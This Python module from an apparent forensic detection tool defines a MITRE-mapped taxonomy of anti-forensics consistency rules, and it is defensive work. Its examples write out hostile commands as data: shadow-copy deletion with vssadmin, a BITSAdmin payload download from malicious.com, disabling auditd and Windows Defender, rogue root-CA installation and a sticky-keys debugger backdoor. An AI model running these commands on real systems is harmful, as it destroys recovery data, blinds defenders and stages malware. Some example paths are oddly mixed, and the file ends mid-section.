"""
engine/rule_language.py
ArtifactScan — Formal Consistency Rule Language

This module implements the formal rule language described in the research proposal:
  "Formalize artifact consistency relationships mathematically as constraints,
   dependencies, or rules"

Every rule is expressed as a ConsistencyRule object with:
  - ID and category
  - Source artifacts involved (what we check)
  - Predicate (the logical relationship that must hold)
  - Violation meaning (what the violation implies)
  - Confidence weight
  - MITRE ATT&CK mapping
  - Example of violation

This taxonomy documents ALL 50+ consistency rules, satisfying the research
objective: "Create taxonomy of consistency rules for Windows systems (target: 50+ rules)"

Rule types:
  ATTRIBUTE   — property of a single artifact (e.g. impossible timestamp value)
  TEMPORAL    — ordering constraint between timestamps
  RELATIONAL  — existence dependency between two artifact sources
  STATISTICAL — distribution-based anomaly (e.g. clustering, outliers)
  SEQUENTIAL  — ordering in a sequence (e.g. USN journal sequence numbers)
"""

from dataclasses import dataclass, asdict
from typing import Optional


@dataclass
class ConsistencyRule:
    """
    Formal specification of a consistency rule.

    Predicate notation:
      ∃(X)          — artifact X exists
      ¬∃(X)         — artifact X does not exist
      T(X)          — timestamp of artifact X
      V(X, attr)    — value of attribute 'attr' of artifact X
      X.src         — source domain of artifact X
      →             — logical implication
      ∧             — logical AND
      ∨             — logical OR
      ≤, ≥, ≠       — comparison operators
      |T(A)−T(B)|   — absolute timestamp delta
    """
    rule_id:        str            # e.g. "R-ATTR-001"
    category:       str            # ATTRIBUTE / TEMPORAL / RELATIONAL / STATISTICAL / SEQUENTIAL
    name:           str
    sources:        list[str]      # artifact source domains involved
    predicate:      str            # formal predicate (human-readable logic)
    violation_meaning: str         # what a violation implies forensically
    confidence:     float          # detection confidence 0.0-1.0
    mitre_id:       str
    mitre_name:     str
    example:        str            # example of a violation
    implemented_as: str            # which rule tag or IC this maps to
    threshold:      Optional[str] = None  # threshold or parameter if applicable


# ══════════════════════════════════════════════════════════════════════════════
# CATEGORY: ATTRIBUTE RULES (R-ATTR-*)
# Single-source attribute validity checks
# ══════════════════════════════════════════════════════════════════════════════

ATTRIBUTE_RULES = [
    ConsistencyRule(
        rule_id="R-ATTR-001",
        category="ATTRIBUTE",
        name="File timestamp year bounds",
        sources=["mft"],
        predicate="∀f ∈ MFT: 2000 ≤ year(T_SI_modified(f)) ≤ current_year + 1",
        violation_meaning="Timestamps before 2000 or in the future were set to arbitrary values — timestomping",
        confidence=0.80,
        mitre_id="T1070.006", mitre_name="Timestomp",
        example="file.exe with $SI_modified = 1995-01-01 00:00:00",
        implemented_as="T3:impossible_year",
        threshold="year < 2000 OR year > current_year + 1"
    ),
    ConsistencyRule(
        rule_id="R-ATTR-002",
        category="ATTRIBUTE",
        name="Fractional second anomaly",
        sources=["mft"],
        predicate="∀f ∈ MFT: if most(T.nanoseconds ≠ 0) then T_SI(f).nanoseconds ≠ 0",
        violation_meaning="Timestamps with .000 fractional seconds when system-wide distribution shows non-zero fractions indicate manual timestamp setting",
        confidence=0.72,
        mitre_id="T1070.006", mitre_name="Timestomp",
        example="svchost.exe timestamp = 2024-01-01 00:00:00.000 while all other system files have non-zero nanoseconds",
        implemented_as="R-ATTR-002 (new)",
        threshold="nanoseconds = 0 while system baseline shows >95% non-zero"
    ),
    ConsistencyRule(
        rule_id="R-ATTR-003",
        category="ATTRIBUTE",
        name="Event log file minimum size",
        sources=["mft", "evtx"],
        predicate="∀f ∈ MFT where fname.endswith('.evtx'): size(f) > 0",
        violation_meaning="Zero-size EVTX file means log was cleared; EVTX header alone is 4096 bytes minimum",
        confidence=0.85,
        mitre_id="T1070.001", mitre_name="Clear Windows Event Logs",
        example="Security.evtx with size = 0 bytes",
        implemented_as="L1:win_log_zero_evtx",
        threshold="size == 0"
    ),
    ConsistencyRule(
        rule_id="R-ATTR-004",
        category="ATTRIBUTE",
        name="Prefetch file naming convention",
        sources=["mft"],
        predicate="∀f ∈ Prefetch: fname matches pattern '^[A-Z0-9_\\-]+\\-[A-F0-9]{8}\\.pf$'",
        violation_meaning="Prefetch files with non-standard names may indicate manual creation or tampering with the prefetch directory",
        confidence=0.65,
        mitre_id="T1070.004", mitre_name="File Deletion",
        example="EVIL.EXE-AAAAAAAA.pf does not match expected hash format",
        implemented_as="R-ATTR-004 (new)",
        threshold="regex mismatch"
    ),
    ConsistencyRule(
        rule_id="R-ATTR-005",
        category="ATTRIBUTE",
        name="System binary size plausibility",
        sources=["mft"],
        predicate="∀f ∈ SYSTEM32: size(f) > 0 ∧ size(f) < 500MB",
        violation_meaning="Zero-size system binary indicates wiping; abnormally large system binary indicates content injection",
        confidence=0.70,
        mitre_id="T1070.004", mitre_name="File Deletion",
        example=r"svchost.exe with size = 0 bytes in C:/Windows\/System32\\",
        implemented_as="S1:wiped_executable",
        threshold="size == 0 for executable in system paths"
    ),
]

# ══════════════════════════════════════════════════════════════════════════════
# CATEGORY: TEMPORAL RULES (R-TEMP-*)
# Ordering and sequence constraints on timestamps
# ══════════════════════════════════════════════════════════════════════════════

TEMPORAL_RULES = [
    ConsistencyRule(
        rule_id="R-TEMP-001",
        category="TEMPORAL",
        name="$SI vs $FN timestamp consistency",
        sources=["mft"],
        predicate="∀f ∈ MFT: |T_SI_modified(f) − T_FN_modified(f)| ≤ 3600s",
        violation_meaning="$SI modified by user-space tool after $FN was set by kernel; definitive timestomping indicator",
        confidence=0.90,
        mitre_id="T1070.006", mitre_name="Timestomp",
        example="$SI_modified = 2010-01-01, $FN_modified = 2024-06-15, delta = 14 years",
        implemented_as="T1:timestomp_SI_FN",
        threshold="delta > 3600 seconds"
    ),
    ConsistencyRule(
        rule_id="R-TEMP-002",
        category="TEMPORAL",
        name="Created before modified",
        sources=["mft"],
        predicate="∀f ∈ MFT: T_SI_created(f) ≤ T_SI_modified(f)",
        violation_meaning="File cannot be modified before it was created; proves SI timestamps were set to arbitrary values",
        confidence=0.88,
        mitre_id="T1070.006", mitre_name="Timestomp",
        example="T_created = 2024-06-15, T_modified = 2024-01-01",
        implemented_as="T2:created_after_modified",
        threshold="delta > 60 seconds"
    ),
    ConsistencyRule(
        rule_id="R-TEMP-003",
        category="TEMPORAL",
        name="Created before accessed",
        sources=["mft"],
        predicate="∀f ∈ MFT: T_SI_created(f) ≤ T_SI_accessed(f)",
        violation_meaning="File cannot be accessed before it existed; proves SI accessed timestamp was set backwards",
        confidence=0.88,
        mitre_id="T1070.006", mitre_name="Timestomp",
        example="T_created = 2024-06-15, T_accessed = 2024-01-01",
        implemented_as="T2:created_after_accessed",
        threshold="delta > 60 seconds"
    ),
    ConsistencyRule(
        rule_id="R-TEMP-004",
        category="TEMPORAL",
        name="File access event log timing",
        sources=["mft", "evtx"],
        predicate="∀f where T_accessed(f) = T: ∃event in EventLog where |T_event − T| ≤ 600s",
        violation_meaning="File access with no corresponding event log entry within 10 minutes indicates log deletion or log auditing was disabled post-access",
        confidence=0.68,
        mitre_id="T1070.001", mitre_name="Clear Windows Event Logs",
        example="File accessed at 14:00 but Security log has no entries from 13:50 to 14:10",
        implemented_as="R-TEMP-004 (new — IC6 partial coverage)",
        threshold="10-minute window (600 seconds)"
    ),
    ConsistencyRule(
        rule_id="R-TEMP-005",
        category="TEMPORAL",
        name="Process creation before termination",
        sources=["evtx"],
        predicate="∀proc: T_event4688(proc) < T_event4689(proc)",
        violation_meaning="Process termination event before creation event indicates log tampering or event injection",
        confidence=0.82,
        mitre_id="T1070.001", mitre_name="Clear Windows Event Logs",
        example="Event 4689 (process exit) at 13:00 but Event 4688 (process start) at 14:00 for same PID",
        implemented_as="R-TEMP-005 (new)",
        threshold="4689 timestamp < 4688 timestamp for same PID"
    ),
    ConsistencyRule(
        rule_id="R-TEMP-006",
        category="TEMPORAL",
        name="Prefetch timestamp vs MFT modified",
        sources=["mft", "prefetch"],
        predicate="∀pf ∈ Prefetch: T_last_run(pf) ≤ T_current + 60s",
        violation_meaning="Prefetch last-run timestamp in the future indicates prefetch file was manually edited",
        confidence=0.78,
        mitre_id="T1070.004", mitre_name="File Deletion",
        example="CMD.EXE prefetch shows last run = 2099-01-01",
        implemented_as="R-TEMP-006 (new)",
        threshold="last_run > now + 60 seconds"
    ),
]

# ══════════════════════════════════════════════════════════════════════════════
# CATEGORY: RELATIONAL RULES (R-REL-*)
# Cross-source existence and reference dependencies
# ══════════════════════════════════════════════════════════════════════════════

RELATIONAL_RULES = [
    ConsistencyRule(
        rule_id="R-REL-001",
        category="RELATIONAL",
        name="Running process binary on disk",
        sources=["memory", "mft"],
        predicate="∀proc ∈ pslist: ∃f ∈ MFT_live where path(proc) = path(f)",
        violation_meaning="Process running in memory with no binary on disk — binary deleted after execution (process injection or in-memory execution)",
        confidence=0.88,
        mitre_id="T1070.004", mitre_name="File Deletion",
        example=r"evil.exe running at C:/Users\\Public\\evil.exe but MFT has no such entry",
        implemented_as="IC1:ghost_process"
    ),
    ConsistencyRule(
        rule_id="R-REL-002",
        category="RELATIONAL",
        name="Prefetch entry implies event log",
        sources=["prefetch", "evtx"],
        predicate="∀pf ∈ Prefetch: ∃event(4688) where exe_name(event) = binary(pf)",
        violation_meaning="Execution confirmed by prefetch has no event log record — log was cleared after execution",
        confidence=0.72,
        mitre_id="T1070.001", mitre_name="Clear Windows Event Logs",
        example="mimikatz.pf exists but no Event 4688 for mimikatz.exe",
        implemented_as="IC2:silent_execution"
    ),
    ConsistencyRule(
        rule_id="R-REL-003",
        category="RELATIONAL",
        name="Registry Run key implies binary",
        sources=["registry", "mft"],
        predicate="∀key ∈ Registry.Run: ∃f ∈ MFT_live where path(key.value) = path(f)",
        violation_meaning="Persistence key references a binary that was deleted — cleanup attempted but registry not cleaned",
        confidence=0.80,
        mitre_id="T1547.001", mitre_name="Registry Run Keys",
        example=r"HKLM\\Run\/Update = C:/Users\\Public\\payload.exe but payload.exe not in MFT",
        implemented_as="IC3:orphaned_reference / P1:orphaned_run_key"
    ),
    ConsistencyRule(
        rule_id="R-REL-004",
        category="RELATIONAL",
        name="Service ImagePath implies binary",
        sources=["registry", "mft"],
        predicate="∀svc ∈ Registry.Services: ∃f ∈ MFT_live where path(svc.ImagePath) = path(f)",
        violation_meaning="Service installed but binary deleted — rootkit or post-exploitation cleanup",
        confidence=0.82,
        mitre_id="T1543.003", mitre_name="Windows Service",
        example=r"HKLM\/Services\\malware_svc\\ImagePath = C:/Windows\\malware.sys not in MFT",
        implemented_as="P3:service_no_binary"
    ),
    ConsistencyRule(
        rule_id="R-REL-005",
        category="RELATIONAL",
        name="Service installation implies Event 7045",
        sources=["registry", "evtx"],
        predicate="∀svc ∈ Registry.Services \\ LEGIT_SVCS: ∃event(7045) where service_name(event) = name(svc)",
        violation_meaning="Service exists in registry without installation event — direct registry manipulation, rootkit behavior",
        confidence=0.80,
        mitre_id="T1543.003", mitre_name="Windows Service",
        example="rootkit_svc in registry but Event 7045 never fired",
        implemented_as="IC8:silent_service"
    ),
    ConsistencyRule(
        rule_id="R-REL-006",
        category="RELATIONAL",
        name="Shimcache execution implies traces",
        sources=["shimcache", "mft", "prefetch", "evtx"],
        predicate="∀b ∈ Shimcache: count(∃b_in_MFT, ∃b_in_Prefetch, ∃event_4688(b)) ≥ 1",
        violation_meaning="Shimcache proves execution but all three corroborating traces absent — systematic evidence wipe",
        confidence=0.78,
        mitre_id="T1070.004", mitre_name="File Deletion",
        example="payload.exe in Shimcache, not in MFT, no .pf file, no Event 4688",
        implemented_as="IC5:triple_absence"
    ),
    ConsistencyRule(
        rule_id="R-REL-007",
        category="RELATIONAL",
        name="MFT deleted entry implies USN record",
        sources=["mft", "usn"],
        predicate="∀f_deleted ∈ MFT: ∃usn_entry where filename(usn_entry) = filename(f_deleted)",
        violation_meaning="Deleted file in MFT with no USN record indicates USN journal was partially cleared",
        confidence=0.68,
        mitre_id="T1070.004", mitre_name="File Deletion",
        example="deleted.exe in MFT unallocated but no USN entry for its deletion",
        implemented_as="L5:usn_journal_gap (partial)"
    ),
    ConsistencyRule(
        rule_id="R-REL-008",
        category="RELATIONAL",
        name="Registry MRU list consistency",
        sources=["registry", "mft"],
        predicate="∀f ∈ Registry.MRU: |T_MRU(f) − T_SI_accessed(f)| ≤ 300s",
        violation_meaning="File in MRU list with accessed timestamp inconsistent with MRU timestamp indicates either MRU or MFT timestamp was manipulated",
        confidence=0.72,
        mitre_id="T1070.006", mitre_name="Timestomp",
        example="document.docx in MRU with timestamp 14:30 but MFT T_accessed = 09:00",
        implemented_as="R-REL-008 (new)",
        threshold="delta > 300 seconds"
    ),
    ConsistencyRule(
        rule_id="R-REL-009",
        category="RELATIONAL",
        name="Scheduled task implies binary",
        sources=["mft", "evtx"],
        predicate="∀task ∈ Tasks: ∃f ∈ MFT_live where path(task.command) = path(f)",
        violation_meaning="Scheduled task references deleted binary — payload was used and cleaned up but task XML remained",
        confidence=0.78,
        mitre_id="T1053.005", mitre_name="Scheduled Task",
        example=r"Task XML at System32\/Tasks\/Update references C:/Temp\\updater.exe not in MFT",
        implemented_as="P2:task_no_binary"
    ),
    ConsistencyRule(
        rule_id="R-REL-010",
        category="RELATIONAL",
        name="Process parent chain integrity",
        sources=["memory"],
        predicate="∀proc ∈ pslist: proc.PPID = 0 ∨ proc.PPID = 4 ∨ ∃parent ∈ pslist where parent.PID = proc.PPID",
        violation_meaning="Process claims parent that does not exist in process list — PPID spoofing to hide process chain",
        confidence=0.85,
        mitre_id="T1134.004", mitre_name="Parent PID Spoofing",
        example="evil.exe claims PPID=9999 but no process with PID=9999 in pslist",
        implemented_as="IC9:orphaned_process"
    ),
    ConsistencyRule(
        rule_id="R-REL-011",
        category="RELATIONAL",
        name="ADS executable payload",
        sources=["mft"],
        predicate="∀f ∈ MFT: ¬∃ADS(f) where extension(ADS.name) ∈ {.exe, .dll, .ps1, .vbs, .bat}",
        violation_meaning="Executable content hidden in NTFS Alternate Data Stream — data hiding technique",
        confidence=0.88,
        mitre_id="T1564.004", mitre_name="NTFS File Attributes",
        example="document.docx:payload.exe — executable hidden inside Word document ADS",
        implemented_as="S2:ads_executable_payload"
    ),
    ConsistencyRule(
        rule_id="R-REL-012",
        category="RELATIONAL",
        name="VSS deletion implies recovery inhibition",
        sources=["evtx", "mft"],
        predicate="∀system where vssadmin_executed: ∃evidence_of_deletion in (EventLog ∨ Prefetch ∨ Shimcache)",
        violation_meaning="Shadow copy deletion destroys forensic recovery capability — near-universal in ransomware",
        confidence=0.92,
        mitre_id="T1490", mitre_name="Inhibit System Recovery",
        example="vssadmin.exe in Prefetch but no shadow copies in VSS catalog",
        implemented_as="S3:vss_deletion_*"
    ),
]

# ══════════════════════════════════════════════════════════════════════════════
# CATEGORY: STATISTICAL RULES (R-STAT-*)
# Distribution-based and population-level anomalies
# ══════════════════════════════════════════════════════════════════════════════

STATISTICAL_RULES = [
    ConsistencyRule(
        rule_id="R-STAT-001",
        category="STATISTICAL",
        name="Timestamp clustering anomaly",
        sources=["mft"],
        predicate="∀f ∈ MFT: |Z-score(T_SI_modified(f))| ≤ 3.0 (within population)",
        violation_meaning="Timestamp is a statistical outlier in the population — bulk timestomping script set many files to same value",
        confidence=0.75,
        mitre_id="T1070.006", mitre_name="Timestomp",
        example="500 files all have T_modified = 2010-01-01 00:00:00 while rest of system has diverse timestamps",
        implemented_as="T3:timestamp_cluster_outlier",
        threshold="Z-score > 3.0 sigma from population mean"
    ),
    ConsistencyRule(
        rule_id="R-STAT-002",
        category="STATISTICAL",
        name="USN journal sequence gap",
        sources=["usn"],
        predicate="∀(usn_i, usn_j) consecutive: |seq(usn_j) − seq(usn_i)| ≤ mean + 3σ",
        violation_meaning="Large gap in USN sequence numbers indicates selective deletion of journal entries to cover file operations",
        confidence=0.70,
        mitre_id="T1070.004", mitre_name="File Deletion",
        example="USN entries at sequence 10000, 10001, 10002 then jump to 15000",
        implemented_as="L5:usn_journal_gap",
        threshold="gap > mean + 3*sigma"
    ),
    ConsistencyRule(
        rule_id="R-STAT-003",
        category="STATISTICAL",
        name="File entropy anomaly",
        sources=["mft"],
        predicate="∀f ∈ {.exe, .dll} in suspicious_paths: entropy(f.content) ≤ 7.2 bits/byte",
        violation_meaning="Executable with near-maximum entropy is packed or encrypted — obfuscated payload",
        confidence=0.78,
        mitre_id="T1027.002", mitre_name="Software Packing",
        example=r"update.exe in C:/Users\\Public\\ has entropy 7.9 bits/byte (near-random)",
        implemented_as="O1:high_entropy_executable",
        threshold="Shannon entropy > 7.2 bits/byte"
    ),
    ConsistencyRule(
        rule_id="R-STAT-004",
        category="STATISTICAL",
        name="Event log volume anomaly",
        sources=["evtx", "usn"],
        predicate="∀hour H: if USN_count(H) > 5 then EventLog_count(H) > 0",
        violation_meaning="Active filesystem with zero event log entries in the same hour — log clearing during active session",
        confidence=0.85,
        mitre_id="T1070.001", mitre_name="Clear Windows Event Logs",
        example="14:00-15:00: 47 USN entries but 0 event log entries",
        implemented_as="IC6:timeline_gap",
        threshold="USN entries ≥ 5, event log entries = 0, same 1-hour window"
    ),
    ConsistencyRule(
        rule_id="R-STAT-005",
        category="STATISTICAL",
        name="Process creation rate anomaly",
        sources=["evtx"],
        predicate="∀window(5min): count(Event_4688) ≤ baseline_mean + 3σ",
        violation_meaning="Abnormally high process creation rate indicates automated tool execution or lateral movement",
        confidence=0.72,
        mitre_id="T1059", mitre_name="Command and Scripting Interpreter",
        example="200 process creation events in 5 minutes when baseline is 10±3",
        implemented_as="R-STAT-005 (new)",
        threshold="count > mean + 3*sigma per 5-minute window"
    ),
]

# ══════════════════════════════════════════════════════════════════════════════
# CATEGORY: SEQUENTIAL RULES (R-SEQ-*)
# Ordering and sequence integrity rules
# ══════════════════════════════════════════════════════════════════════════════

SEQUENTIAL_RULES = [
    ConsistencyRule(
        rule_id="R-SEQ-001",
        category="SEQUENTIAL",
        name="Event log sequence continuity",
        sources=["evtx"],
        predicate="∀(event_i, event_j) consecutive: record_id(event_j) = record_id(event_i) + 1",
        violation_meaning="Gap in event record IDs indicates selective event deletion",
        confidence=0.75,
        mitre_id="T1070.001", mitre_name="Clear Windows Event Logs",
        example="Records ...4521, 4522, 4523, 4600, 4601... — records 4524-4599 deleted",
        implemented_as="R-SEQ-001 (new)",
        threshold="record_id gap > 1"
    ),
    ConsistencyRule(
        rule_id="R-SEQ-002",
        category="SEQUENTIAL",
        name="Process logon session integrity",
        sources=["evtx"],
        predicate="∀session S: ∃Event_4624(S) ∧ ∃Event_4634(S) ∧ T_4624(S) < T_4634(S)",
        violation_meaning="Logon without logoff, or logoff before logon — log clearing removed part of the session",
        confidence=0.73,
        mitre_id="T1070.001", mitre_name="Clear Windows Event Logs",
        example="Event 4634 (logoff) for session X but no Event 4624 (logon) for session X",
        implemented_as="R-SEQ-002 (new)",
        threshold="unpaired logon/logoff events"
    ),
    ConsistencyRule(
        rule_id="R-SEQ-003",
        category="SEQUENTIAL",
        name="Service start-stop sequence",
        sources=["evtx"],
        predicate="∀service S: Events(S) sequence is 7045→7036(start)→7036(stop)",
        violation_meaning="Service stop without prior start, or start without installation event — log tampering",
        confidence=0.70,
        mitre_id="T1070.001", mitre_name="Clear Windows Event Logs",
        example="Event 7036 service stopped for malware_svc but no Event 7036 service started",
        implemented_as="R-SEQ-003 (new)",
        threshold="stop without start, or start without 7045 install"
    ),
    ConsistencyRule(
        rule_id="R-SEQ-004",
        category="SEQUENTIAL",
        name="File creation before deletion",
        sources=["usn", "mft"],
        predicate="∀f: T_USN_create(f) < T_USN_delete(f)",
        violation_meaning="Deletion timestamp before creation timestamp in USN journal — journal manipulation",
        confidence=0.82,
        mitre_id="T1070.004", mitre_name="File Deletion",
        example="USN shows delete at 10:00 but create at 14:00 for same file inode",
        implemented_as="R-SEQ-004 (new)",
        threshold="T_delete < T_create"
    ),
    ConsistencyRule(
        rule_id="R-SEQ-005",
        category="SEQUENTIAL",
        name="UAC bypass registry key ordering",
        sources=["registry"],
        predicate="∀key ∈ {ms-settings/shell/open/command}: key was not present before attack window",
        violation_meaning="UAC bypass registry key exists — privilege escalation attempt",
        confidence=0.88,
        mitre_id="T1548.002", mitre_name="UAC Bypass",
        example=r"HKCU\/Classes\\ms-settings\\shell\\open\\command contains cmd.exe",
        implemented_as="A2:uac_bypass_registry"
    ),
    ConsistencyRule(
        rule_id="R-SEQ-006",
        category="SEQUENTIAL",
        name="LOLBAS execution path legitimacy",
        sources=["shimcache", "prefetch", "evtx"],
        predicate="∀b ∈ LOLBAS_BINS: path(b) ∈ LEGIT_SYSTEM_PATHS[b]",
        violation_meaning="Living-off-the-land binary executed from non-standard path — masquerading or proxy execution",
        confidence=0.75,
        mitre_id="T1218", mitre_name="Signed Binary Proxy Execution",
        example=r"certutil.exe executed from C:/Users\/Attacker\\ instead of C:/Windows\/System32\\",
        implemented_as="E4:lolbas_execution"
    ),
]

# ══════════════════════════════════════════════════════════════════════════════
# CATEGORY: DYNAMIC RULES (R-DYN-*)
# Live system behavioral rules (ETW/eBPF)
# ══════════════════════════════════════════════════════════════════════════════

DYNAMIC_RULES = [
    ConsistencyRule(
        rule_id="R-DYN-001",
        category="DYNAMIC",
        name="Live log file deletion",
        sources=["etw_kernel_file", "ebpf_unlink"],
        predicate="¬unlink(f) where f.extension ∈ {.evtx, .log, .pf}",
        violation_meaning="Sensitive forensic artifact deleted in real time",
        confidence=0.90,
        mitre_id="T1070.001", mitre_name="Clear Windows Event Logs",
        example="unlink('/var/log/auth.log') intercepted via eBPF",
        implemented_as="D1:live_log_deleted"
    ),
    ConsistencyRule(
        rule_id="R-DYN-002",
        category="DYNAMIC",
        name="Live timestamp modification",
        sources=["etw_kernel_file", "ebpf_utimensat"],
        predicate="¬SetFileInformation(f, FileBasicInfo) where f ∈ PROTECTED_PATHS",
        violation_meaning="Timestamp modification on protected forensic artifact",
        confidence=0.88,
        mitre_id="T1070.006", mitre_name="Timestomp",
        example=r"SetFileInformation on C:/Windows\\Prefetch\/CMD.EXE-ABC.p",
        implemented_as="D2:live_timestamp_modification"
    ),
    ConsistencyRule(
        rule_id="R-DYN-003",
        category="DYNAMIC",
        name="Cross-process memory injection",
        sources=["etw_kernel_process"],
        predicate="¬VirtualAllocEx(target_pid) where target_pid ≠ source_pid",
        violation_meaning="Process injecting code into another process — classic injection indicator",
        confidence=0.90,
        mitre_id="T1055", mitre_name="Process Injection",
        example="VirtualAllocEx(target_pid=500, source_pid=1234) — different processes",
        implemented_as="D3:live_process_injection_attempt"
    ),
    ConsistencyRule(
        rule_id="R-DYN-004",
        category="DYNAMIC",
        name="Anti-forensic command execution",
        sources=["etw_kernel_process", "ebpf_execve"],
        predicate="¬execve(cmd) where cmd ∈ ANTIF_COMMANDS",
        violation_meaning="Known anti-forensic tool or command executed",
        confidence=0.95,
        mitre_id="T1070", mitre_name="Indicator Removal",
        example="execve('vssadmin delete shadows /all /quiet')",
        implemented_as="D4:live_antif_command"
    ),
    ConsistencyRule(
        rule_id="R-DYN-005",
        category="DYNAMIC",
        name="Execution from memory filesystem",
        sources=["ebpf_execve"],
        predicate="¬execve(f) where path(f) ∈ {/tmp/, /dev/shm/, /var/tmp/}",
        violation_meaning="Binary executed from memory-backed temporary filesystem — in-memory dropper",
        confidence=0.82,
        mitre_id="T1059", mitre_name="Command and Scripting Interpreter",
        example="execve('/dev/shm/payload') — no persistent disk artifact",
        implemented_as="D5:live_exec_from_temp"
    ),
    ConsistencyRule(
        rule_id="R-DYN-006",
        category="DYNAMIC",
        name="SDelete-style rename pattern",
        sources=["etw_kernel_file", "ebpf_rename"],
        predicate="¬rename(f, g) where g.name matches '^Z{5,}\\.Z{1,3}$'",
        violation_meaning="SDelete secure deletion renames files to ZZZZZ.ZZZ before overwriting",
        confidence=0.88,
        mitre_id="T1070.004", mitre_name="File Deletion",
        example="rename('evidence.log', 'ZZZZZZZ.ZZZ')",
        implemented_as="D3:live_sdelete_rename"
    ),
    ConsistencyRule(
        rule_id="R-DYN-007",
        category="DYNAMIC",
        name="auditd service manipulation",
        sources=["ebpf_execve", "ebpf_syscall"],
        predicate="¬(systemctl stop auditd) ∧ ¬(auditctl -e 0)",
        violation_meaning="Linux audit daemon disabled — prevents logging of subsequent attacker actions",
        confidence=0.90,
        mitre_id="T1562.001", mitre_name="Disable or Modify Tools",
        example="execve('auditctl', ['-e', '0'])",
        implemented_as="D4:live_auditd_manipulation"
    ),
    ConsistencyRule(
        rule_id="R-DYN-008",
        category="DYNAMIC",
        name="Suspicious parent-child process spawn",
        sources=["etw_kernel_process"],
        predicate="¬(parent, child) ∈ BAD_CHAINS",
        violation_meaning="Known-bad process chain indicating exploitation or LOLBAS abuse",
        confidence=0.85,
        mitre_id="T1059", mitre_name="Command and Scripting Interpreter",
        example="winword.exe spawning powershell.exe — macro-based exploitation",
        implemented_as="D5:live_suspicious_spawn"
    ),
]


# ══════════════════════════════════════════════════════════════════════════════
# CATEGORY: BEHAVIORAL RULES (R-BEH-*)
# Combining static + dynamic signals into behavioral patterns
# ══════════════════════════════════════════════════════════════════════════════

BEHAVIORAL_RULES = [
    ConsistencyRule(
        rule_id="R-BEH-001",
        category="BEHAVIORAL",
        name="Process masquerade path mismatch",
        sources=["shimcache", "prefetch", "memory"],
        predicate="∀b ∈ KNOWN_BINARIES: path(b) ∈ LEGIT_PATHS[b]",
        violation_meaning="Binary name matches known system binary but path is non-standard — masquerading",
        confidence=0.88,
        mitre_id="T1036.005", mitre_name="Match Legitimate Name/Location",
        example=r"svchost.exe running from C:/Users/Attacker\ instead of System32",
        implemented_as="E2:process_masquerade"
    ),
    ConsistencyRule(
        rule_id="R-BEH-002",
        category="BEHAVIORAL",
        name="Office application spawning shell",
        sources=["evtx", "memory", "shimcache"],
        predicate="¬(parent ∈ OFFICE_APPS) → (child ∈ SHELLS)",
        violation_meaning="Office application spawning command shell — macro exploitation or phishing payload",
        confidence=0.85,
        mitre_id="T1059", mitre_name="Command and Scripting Interpreter",
        example="winword.exe spawning cmd.exe or powershell.exe",
        implemented_as="E3:suspicious_parent_child"
    ),
    ConsistencyRule(
        rule_id="R-BEH-003",
        category="BEHAVIORAL",
        name="Compiler execution after file drop",
        sources=["shimcache", "mft"],
        predicate="if compiler_executed ∧ ∃source_file in temp: flag as compile-after-delivery",
        violation_meaning="Attacker dropped source code and compiled on target to avoid binary signature detection",
        confidence=0.75,
        mitre_id="T1027.004", mitre_name="Compile After Delivery",
        example="csc.exe executed, source .cs file found in temp directory",
        implemented_as="O2:compiler_executed"
    ),
    ConsistencyRule(
        rule_id="R-BEH-004",
        category="BEHAVIORAL",
        name="BITS job external download",
        sources=["evtx", "registry"],
        predicate="∀bits_job: destination_url.domain ∈ TRUSTED_DOMAINS",
        violation_meaning="BITS job downloading from external untrusted domain — C2 communication or payload staging",
        confidence=0.82,
        mitre_id="T1197", mitre_name="BITS Jobs",
        example="BITSAdmin /transfer job http://malicious.com/payload.exe C:/Temp\\",
        implemented_as="B1:bits_external_download"
    ),
    ConsistencyRule(
        rule_id="R-BEH-005",
        category="BEHAVIORAL",
        name="Security tool termination sequence",
        sources=["evtx", "registry"],
        predicate="¬(sc stop | taskkill) targeting SECURITY_TOOLS",
        violation_meaning="Deliberate termination of security software — defense evasion preparation",
        confidence=0.88,
        mitre_id="T1562.001", mitre_name="Disable or Modify Tools",
        example="sc stop WinDefend executed before payload deployment",
        implemented_as="X1:security_tool_disabled"
    ),
    ConsistencyRule(
        rule_id="R-BEH-006",
        category="BEHAVIORAL",
        name="PowerShell encoded command execution",
        sources=["evtx", "shimcache", "prefetch"],
        predicate="¬powershell(-enc | -encodedcommand) where length(base64) > 50",
        violation_meaning="Base64-encoded PowerShell command — obfuscation of malicious script content",
        confidence=0.82,
        mitre_id="T1027.010", mitre_name="Command Obfuscation",
        example="powershell.exe -enc SGVsbG8gV29ybGQ=... (long base64 payload)",
        implemented_as="O3:powershell_base64_encoded"
    ),
    ConsistencyRule(
        rule_id="R-BEH-007",
        category="BEHAVIORAL",
        name="Root certificate store modification",
        sources=["registry", "evtx"],
        predicate="¬modify(HKLM\\\\SystemCertificates\\Root\\Certificates) by non-system process",
        violation_meaning="Rogue root CA installed — enables MITM attacks or bypasses code-signing verification",
        confidence=0.82,
        mitre_id="T1553.004", mitre_name="Install Root Certificate",
        example="certutil.exe -addstore Root malicious_ca.crt executed",
        implemented_as="C1:root_cert_installed_certutil"
    ),
    ConsistencyRule(
        rule_id="R-BEH-008",
        category="BEHAVIORAL",
        name="IFEO debugger hijacking",
        sources=["registry"],
        predicate="neg IFEO[accessibility_binary].Debugger = cmd.exe or powershell.exe",
        violation_meaning="Accessibility binary (sethc.exe, magnify.exe) replaced with shell — sticky keys backdoor",
        confidence=0.88,
        mitre_id="T1546.008", mitre_name="Accessibility Features",
        example="IFEO/sethc.exe/Debugger = cmd.exe (sticky keys backdoor)",
        implemented_as="R1:ifeo_debugger_hijack"
    ),
    ConsistencyRule(
        rule_id="R-BEH-009",
        category="BEHAVIORAL",
        name="Hidden executable in /dev/shm",
        sources=["mft", "linux_log"],
        predicate="¬∃exec ∈ /dev/shm/",
        violation_meaning="Executable in memory-backed tmpfs — fileless execution with no persistent disk artifact",
        confidence=0.85,
        mitre_id="T1059", mitre_name="Command and Scripting Interpreter",
        example="/dev/shm/payload.elf executed and deleted from memory filesystem",
        implemented_as="S4:executable_in_devshm"
    ),
    ConsistencyRule(
        rule_id="R-BEH-010",
        category="BEHAVIORAL",
        name="Direct volume access by user process",
        sources=["evtx", "shimcache"],
        predicate="neg CreateFile on PhysicalDrive by non-system process",
        violation_meaning="Direct raw disk access bypasses filesystem controls and file access monitoring",
        confidence=0.80,
        mitre_id="T1006", mitre_name="Direct Volume Access",
        example=r"malware.exe calls CreateFile on \\\\.\\ PhysicalDrive0 directly",
        implemented_as="V1:direct_volume_access"
    ),
]

# ══════════════════════════════════════════════════════════════════════════════
# COMPLETE RULE TAXONOMY
